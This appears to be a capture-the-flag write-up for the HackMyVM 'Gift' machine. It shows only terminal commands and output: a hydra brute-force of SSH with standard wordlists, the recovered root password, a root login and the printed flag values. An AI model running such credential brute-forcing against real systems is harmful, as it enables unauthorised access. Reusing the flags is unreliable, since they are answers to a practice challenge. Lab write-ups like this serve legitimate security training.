---
date: 2024-11-10T20:01:14+08:00
title : 'HackMyVM-Gift'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ curl http://192.168.31.249/

Dont Overthink. Really, Its simple.
        <!-- Trust me -->

$ hydra -L /usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/wordlists/seclists/Passwords/xato-net-10-million-passwords-1000.txt ssh://192.168.31.249 -V -I
[ATTEMPT] target 192.168.31.249 - login "root" - pass "brian" - 615 of 17004 [child 2] (0/4)
[ATTEMPT] target 192.168.31.249 - login "root" - pass "1987" - 616 of 17004 [child 5] (0/4)
[ATTEMPT] target 192.168.31.249 - login "root" - pass "qweasdzxc" - 617 of 17004 [child 9] (0/4)
[22][ssh] host: 192.168.31.249   login: root   password: simple

$ ssh root@192.168.31.249
gift:~# ls
root.txt  user.txt
gift:~# id
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
gift:~# cat user.txt root.txt
HMV665sXzDS
HMVtyr543FG
```
